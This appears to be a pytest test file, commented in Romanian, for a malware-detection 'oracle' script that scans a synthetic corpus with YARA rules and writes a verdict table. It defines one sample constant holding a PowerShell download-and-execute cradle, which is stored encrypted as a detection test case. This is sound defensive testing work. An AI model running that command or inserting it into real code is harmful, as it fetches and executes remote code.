"""
Scriptul oracolului, de la tabelele de intrare la tabelul de verdicte.

Corpusul e construit aici: câteva texte scurte, două reguli YARA inventate și o
arhivă AES cu un script care arată ca o mostră. Scriptul stă pe disc doar
criptat, altfel antivirusul gazdei l-ar putea muta în carantină. Nimic nu vine
din corpusul real. Ce ar strica o greșeală, fără să se vadă:

    1. un verdict pus în dreptul altui conținut;
    2. un conținut lipsă din tabel;
    3. un tabel calculat cu alt motor sau cu alte reguli decât cele anunțate.
"""

import csv
import hashlib
import io

import pytest
import pyzipper

from app.analysis import whole_file
from app.analysis.params import PARAMETER_SETS
from app.analysis.version import current_version
from app.analysis.yara_scan import ScanFailure, YaraScan
from measurements import oracol
from measurements.oracol import OracleError, load_entries, read_table
from pdp import extract_vector

RULESET = """rule marcaj { strings: $s = "MARKER" condition: $s }

rule scurt { strings: $s = "MARKER" condition: $s and filesize < 100 }
"""

PASSWORD = "parola-de-test"

BENIGN = b"un text oarecare\n"
MARKED = b"..MARKER.."
SCRIPT = b"IEX (New-Object Net.WebClient).DownloadString('http://example.org/a')\n"


def sha(data):
    return hashlib.sha256(data).hexdigest()


def table(header, rows):
    return ("\n".join([header, *(",".join(row) for row in rows)]) + "\n").encode("utf-8")


def aes_archive(*contents, password=PASSWORD):
    buffer = io.BytesIO()
    with pyzipper.AESZipFile(buffer, "w", encryption=pyzipper.WZ_AES) as archive:
        archive.setpassword(password.encode())
        for number, data in enumerate(contents):
            archive.writestr(f"{number}.bin", data)
    return buffer.getvalue()


class Corpus:
    """Fișierele unei rulări; un test strică unul, apoi rulează scriptul."""

    def __init__(self, root, monkeypatch):
        self.root = root
        self.monkeypatch = monkeypatch
        self.output = root / "verdicte.csv"
        self.contents = {BENIGN: ("txt", "altă_extensie_cunoscută"), MARKED: ("", "necunoscută"), SCRIPT: ("ps1", "ps1")}

        (root / "benign.txt").write_bytes(BENIGN)
        (root / "marcat").write_bytes(MARKED)
        (root / "mostra.zip").write_bytes(aes_archive(SCRIPT))
        (root / "reguli.yar").write_bytes(RULESET.encode())

        self.sources = [
            (sha(BENIGN), str(root / "benign.txt"), "fisier"),
            (sha(MARKED), str(root / "marcat"), "fisier"),
            (sha(SCRIPT), str(root / "mostra.zip"), "arhiva_aes"),
        ]
        self.extensions = [(sha(data), *declared) for data, declared in self.contents.items()]
        self.write()

        monkeypatch.setattr(oracol, "RULESET_SHA256", sha(RULESET.encode()))
        monkeypatch.setenv(oracol.PASSWORD_VARIABLE, PASSWORD)

    def write(self):
        # Manifestul are și eticheta, pe care scriptul nu o citește.
        (self.root / "manifest.csv").write_bytes(
            table("sha256,label", [(sha(data), "eticheta") for data in self.contents])
        )
        (self.root / "extensii.csv").write_bytes(table("sha256,extensie,clasa", self.extensions))
        (self.root / "surse.csv").write_bytes(table("sha256,cale,ambalaj", self.sources))
        self.register()

    def register(self, *values):
        values = values or (
            current_version().fingerprint, sha(RULESET.encode()),
            oracol.table_fingerprint(self.root / "extensii.csv"),
        )
        (self.root / "oracol.md").write_text("\n".join(values), encoding="utf-8")

    def run(self):
        return oracol.main([
            "--preregistration", str(self.root / "oracol.md"),
            "--manifest", str(self.root / "manifest.csv"),
            "--extensions", str(self.root / "extensii.csv"),
            "--sources", str(self.root / "surse.csv"),
            "--ruleset", str(self.root / "reguli.yar"),
            "--output", str(self.output),
        ])

    def rows(self):
        with open(self.output, encoding="utf-8", newline="") as opened:
            return {row["sha256"]: row for row in csv.DictReader(opened)}


@pytest.fixture
def corpus(tmp_path, monkeypatch):
    return Corpus(tmp_path, monkeypatch)


def assert_refused(corpus, capsys, reason):
    assert corpus.run() == 1
    assert reason in capsys.readouterr().err
    assert not corpus.output.exists()


# --- Rularea întreagă ---------------------------------------------------------

def test_every_content_gets_its_own_verdict(corpus):
    assert corpus.run() == 0
    rows = corpus.rows()

    assert list(rows) == sorted(sha(data) for data in corpus.contents)
    assert [rows[sha(data)]["verdict_theta_10"] for data in corpus.contents] == [
        "nedetectat", "malițios", "malițios",
    ]
    assert rows[sha(MARKED)]["reguli_yara"] == "marcaj;scurt"
    assert rows[sha(SCRIPT)]["reguli_yara"] == ""
    assert rows[sha(SCRIPT)]["indicatori"].split(";") == ["script_descarcare", "script_executie_dinamica"]


def test_a_row_carries_the_key_of_its_verdict_and_the_context(corpus):
    corpus.run()
    row = corpus.rows()[sha(SCRIPT)]

    assert tuple(row) == oracol.COLUMNS
    assert row["clasa_extensiei"] == "ps1"
    assert row["versiune_motor"] == str(current_version())
    assert row["amprenta_rulesetului"] == sha(RULESET.encode())
    assert row["treapta"] == "T3"
    assert row["familie"] == "script"
    assert row["vector_t1"] == extract_vector(SCRIPT, "ps1").hex()


def test_a_broken_structure_is_noted_on_the_row(corpus):
    # Semnătura PE e la locul ei, dar antetul care îi urmează e tăiat.
    broken = b"MZ" + bytes(58) + (0x40).to_bytes(4, "little") + b"PE\0\0" + b"\xff" * 6
    (corpus.root / "stricat").write_bytes(broken)
    corpus.contents[broken] = ("exe", "pe")
    corpus.extensions.append((sha(broken), "exe", "pe"))
    corpus.sources.append((sha(broken), str(corpus.root / "stricat"), "fisier"))
    corpus.write()

    assert corpus.run() == 0
    row = corpus.rows()[sha(broken)]
    assert (row["familie"], row["note_antet"]) == ("pe", "structura_necitibila")
    assert corpus.rows()[sha(BENIGN)]["note_antet"] == ""


def test_every_threshold_has_its_verdict_and_its_score(corpus):
    corpus.run()
    marked, script = corpus.rows()[sha(MARKED)], corpus.rows()[sha(SCRIPT)]

    # O regulă YARA decide la orice prag; două semne structurale, nu și la 15.
    assert [marked[f"scor_theta_{params.theta}"] for params in PARAMETER_SETS] == ["15", "10", "20"]
    assert {marked[f"verdict_theta_{params.theta}"] for params in PARAMETER_SETS} == {"malițios"}
    assert [script[f"scor_theta_{params.theta}"] for params in PARAMETER_SETS] == ["10", "10", "10"]
    assert script["verdict_theta_5"] == "malițios"
    assert script["verdict_theta_15"] == "nedetectat"


def test_the_extension_comes_from_the_endpoint_not_from_the_host(corpus):
    # Pe gazdă e „marcat”, fără extensie; pe endpoint a ajuns ca .exe.
    corpus.extensions[1] = (sha(MARKED), "exe", "pe")
    corpus.write()

    assert corpus.run() == 0
    assert corpus.rows()[sha(MARKED)]["clasa_extensiei"] == "pe"


def test_a_second_run_gives_the_same_bytes(corpus):
    corpus.run()
    first = corpus.output.read_bytes()
    corpus.output.unlink()
    corpus.run()

    assert corpus.output.read_bytes() == first
    assert b"\r" not in first


def test_the_sample_never_reaches_the_disk(corpus):
    before = {path.name for path in corpus.root.iterdir()}
    corpus.run()

    assert {path.name for path in corpus.root.iterdir()} - before == {"verdicte.csv"}
    assert not any(b"DownloadString" in path.read_bytes() for path in corpus.root.iterdir())


def test_the_output_is_summed_up_without_the_password_or_the_paths(corpus, capsys):
    corpus.run()
    out, err = capsys.readouterr()

    assert "la theta 10: malitios 2, nedetectat 1" in out
    assert sha(corpus.output.read_bytes()) in out
    assert PASSWORD not in out + err
    assert str(corpus.root) not in out + err


# --- Fișierul pe care YARA nu-l poate scana -----------------------------------

def test_a_failed_scan_is_a_row_with_its_cause_not_a_stop(corpus, monkeypatch, capsys):
    failed = YaraScan(None, failure=ScanFailure.TIMEOUT, detail="peste 180 s")
    monkeypatch.setattr(whole_file, "scan_file", lambda *_: failed)

    assert corpus.run() == 0
    rows = corpus.rows()
    # Structura scriptului ajunge singură la prag; a textului, nu.
    assert rows[sha(BENIGN)]["verdict_theta_10"] == "analysis_failed"
    assert rows[sha(SCRIPT)]["verdict_theta_10"] == "malițios"
    assert {row["scanare_nereusita"] for row in rows.values()} == {"expirare: peste 180 s"}
    assert "scanari nereusite: 3" in capsys.readouterr().out


def test_a_scan_that_worked_has_no_cause(corpus):
    corpus.run()

    assert {row["scanare_nereusita"] for row in corpus.rows().values()} == {""}


def test_an_engine_defect_stops_everything_and_names_the_content(corpus, monkeypatch):
    def broken(*_):
        raise ZeroDivisionError("defect")

    monkeypatch.setattr(oracol, "judge_file", broken)

    with pytest.raises(ZeroDivisionError) as caught:
        corpus.run()

    assert min(sha(data) for data in corpus.contents) in caught.value.__notes__[0]
    assert not corpus.output.exists()


# --- Pre-înregistrarea --------------------------------------------------------

@pytest.mark.parametrize("position, name", [
    (0, "amprenta motorului"), (1, "amprenta rulesetului"), (2, "amprenta tabelului de extensii"),
])
def test_nothing_runs_unless_every_fingerprint_is_preregistered(corpus, capsys, position, name):
    values = (corpus.root / "oracol.md").read_text(encoding="utf-8").split("\n")
    values[position] = "0" * 64
    corpus.register(*values)

    assert_refused(corpus, capsys, name)


def test_a_shortened_fingerprint_is_not_a_preregistration(corpus, capsys):
    values = (corpus.root / "oracol.md").read_text(encoding="utf-8").split("\n")
    corpus.register(*(value[:12] for value in values))

    assert_refused(corpus, capsys, "nu conține")


def test_a_missing_preregistration_is_refused(corpus, capsys):
    (corpus.root / "oracol.md").unlink()

    assert_refused(corpus, capsys, "Pre-înregistrarea")


def test_the_extension_table_has_the_same_fingerprint_after_a_windows_checkout(corpus):
    path = corpus.root / "extensii.csv"
    before = oracol.table_fingerprint(path)
    path.write_bytes(path.read_bytes().replace(b"\n", b"\r\n"))

    assert oracol.table_fingerprint(path) == before
    assert corpus.run() == 0


def test_a_table_of_verdicts_is_never_overwritten(corpus, capsys):
    corpus.output.write_bytes(b"prima rulare")

    assert corpus.run() == 1
    assert corpus.output.read_bytes() == b"prima rulare"
    assert "există deja" in capsys.readouterr().err


def test_the_output_directory_is_checked_before_the_run(corpus, capsys, monkeypatch):
    monkeypatch.setattr(oracol, "judge_file", lambda *_: pytest.fail("a pornit scanarea"))
    corpus.output = corpus.root / "lipsa" / "verdicte.csv"

    assert_refused(corpus, capsys, "Nu există directorul")


# --- Rulesetul și arhivele ----------------------------------------------------

def test_another_ruleset_is_refused(corpus, capsys):
    (corpus.root / "reguli.yar").write_bytes(RULESET.replace("100", "101").encode())

    assert_refused(corpus, capsys, "Alt ruleset")


@pytest.mark.parametrize("password", ["alta-parola", "", None])
def test_a_wrong_or_missing_password_is_refused(corpus, capsys, password):
    if password is None:
        corpus.monkeypatch.delenv(oracol.PASSWORD_VARIABLE)
    else:
        corpus.monkeypatch.setenv(oracol.PASSWORD_VARIABLE, password)

    assert_refused(corpus, capsys, "nu se poate deschide" if password else oracol.PASSWORD_VARIABLE)


def test_a_corpus_without_archives_needs_no_password(corpus):
    del corpus.contents[SCRIPT], corpus.sources[2], corpus.extensions[2]
    corpus.write()
    corpus.monkeypatch.delenv(oracol.PASSWORD_VARIABLE)

    assert corpus.run() == 0


@pytest.mark.parametrize("archive, reason", [
    (b"nu e o arhiva", "nu se poate deschide"),
    (b"", "nu se poate deschide"),
    (aes_archive(SCRIPT)[:60], "nu se poate deschide"),
    (aes_archive(), "nu conține mostra"),
    (aes_archive(SCRIPT + b" "), "nu conține mostra"),
])
def test_a_broken_or_foreign_archive_is_refused(corpus, capsys, archive, reason):
    (corpus.root / "mostra.zip").write_bytes(archive)

    assert_refused(corpus, capsys, reason)


def test_the_sample_is_found_by_fingerprint_among_several(corpus):
    (corpus.root / "mostra.zip").write_bytes(aes_archive(b"altceva", SCRIPT, b"si altceva"))

    assert corpus.run() == 0
    assert corpus.rows()[sha(SCRIPT)]["familie"] == "script"


def test_an_archive_that_is_the_content_itself_is_judged_unopened(corpus):
    # În corpus sunt și arhive benigne: ele sunt conținutul, nu ambalajul.
    data = aes_archive(b"orice")
    (corpus.root / "arhiva.zip").write_bytes(data)
    corpus.contents[data] = ("zip", "arhivă")
    corpus.extensions.append((sha(data), "zip", "arhivă"))
    corpus.sources.append((sha(data), str(corpus.root / "arhiva.zip"), "fisier"))
    corpus.write()

    assert corpus.run() == 0
    row = corpus.rows()[sha(data)]
    assert (row["familie"], row["indicatori"]) == ("archive", "arhiva_criptata")


# --- Conținutul și tabelele, greșite ------------------------------------------

def test_a_changed_file_is_refused(corpus, capsys):
    (corpus.root / "benign.txt").write_bytes(BENIGN + b".")

    assert_refused(corpus, capsys, "altă amprentă")


def test_all_files_are_looked_for_before_the_first_scan(corpus, capsys, monkeypatch):
    monkeypatch.setattr(oracol, "judge_file", lambda *_: pytest.fail("a pornit scanarea"))
    (corpus.root / "marcat").unlink()

    assert_refused(corpus, capsys, "nu există fișierul")


@pytest.mark.parametrize("name", ["extensions", "sources"])
def test_a_content_missing_from_a_table_is_refused(corpus, capsys, name):
    missing = getattr(corpus, name).pop()
    corpus.write()

    assert_refused(corpus, capsys, f"1 lipsesc, 0 sunt în plus, de exemplu {missing[0]}")


@pytest.mark.parametrize("name, row", [
    ("extensions", ("f" * 64, "txt", "altă_extensie_cunoscută")), ("sources", ("f" * 64, "x", "fisier")),
])
def test_a_content_outside_the_manifest_is_refused(corpus, capsys, name, row):
    getattr(corpus, name).append(row)
    corpus.write()

    assert_refused(corpus, capsys, f"0 lipsesc, 1 sunt în plus, de exemplu {'f' * 64}")


@pytest.mark.parametrize("extension, declared, reason", [
    ("txt", "pe", "clasa lui 'txt' e altă_extensie_cunoscută"),
    ("txt", "", "clasa lui 'txt' e altă_extensie_cunoscută"),
    ("TXT", "altă_extensie_cunoscută", "litere mici"),
    (".txt", "altă_extensie_cunoscută", "litere mici"),
    ("a.txt", "altă_extensie_cunoscută", "nu o extensie"),
])
def test_a_wrong_extension_or_class_is_refused(corpus, capsys, extension, declared, reason):
    corpus.extensions[0] = (sha(BENIGN), extension, declared)
    corpus.write()

    assert_refused(corpus, capsys, reason)


@pytest.mark.parametrize("packaging", ["", "zip", "Fisier"])
def test_an_unknown_packaging_is_refused(corpus, capsys, packaging):
    corpus.sources[0] = (*corpus.sources[0][:2], packaging)
    corpus.write()

    assert_refused(corpus, capsys, "ambalaj necunoscut")


A, B = "a" * 64, "b" * 64


@pytest.mark.parametrize("content, reason", [
    (b"", "coloana sha256 apare de 0 ori"),
    (b"amprenta,cale\n", "coloana sha256 apare de 0 ori"),
    (b"sha256\n" + A.encode(), "coloana cale apare de 0 ori"),
    (b"sha256,cale,cale\n", "coloana cale apare de 2 ori"),
    (b"sha256,cale\n", "nu are niciun rând"),
    (f"sha256,cale\n{A},x\n{A},y\n".encode(), "rândul 3: .* a doua oară"),
    (f"sha256,cale\n{A}\n".encode(), "rândul 2: 1 valori, nu 2"),
    (f"sha256,cale\n{A},x,y\n".encode(), "rândul 2: 3 valori, nu 2"),
    (f"sha256,cale\n{A},x\n\n{B},y\n".encode(), "rândul 3: 0 valori, nu 2"),
    (f"sha256,cale\n{A.upper()},x\n".encode(), "nu e un SHA-256"),
    (f"sha256,cale\n{A[:-1]},x\n".encode(), "nu e un SHA-256"),
    (f"sha256,cale\n{A}a,x\n".encode(), "nu e un SHA-256"),
    (f"sha256,cale\n{A}\xe9,x\n".encode("latin-1"), "nu se poate citi"),
    (f'sha256,cale\n{A},"x\n'.encode(), "nu se poate citi"),
])
def test_a_malformed_table_is_refused(tmp_path, content, reason):
    path = tmp_path / "tabel.csv"
    path.write_bytes(content)

    with pytest.raises(OracleError, match=reason):
        read_table(path, ("cale",))


def test_a_table_written_by_excel_is_read_the_same(tmp_path):
    path = tmp_path / "tabel.csv"
    path.write_bytes(f"﻿sha256,cale,alta\r\n{A},\"x,y\",z\r\n".encode("utf-8"))

    assert read_table(path, ("cale",)) == {A: {"cale": "x,y"}}


def test_a_missing_table_is_refused(corpus):
    with pytest.raises(OracleError, match="nu se poate citi"):
        load_entries(corpus.root / "lipsa.csv", corpus.root / "extensii.csv", corpus.root / "surse.csv")
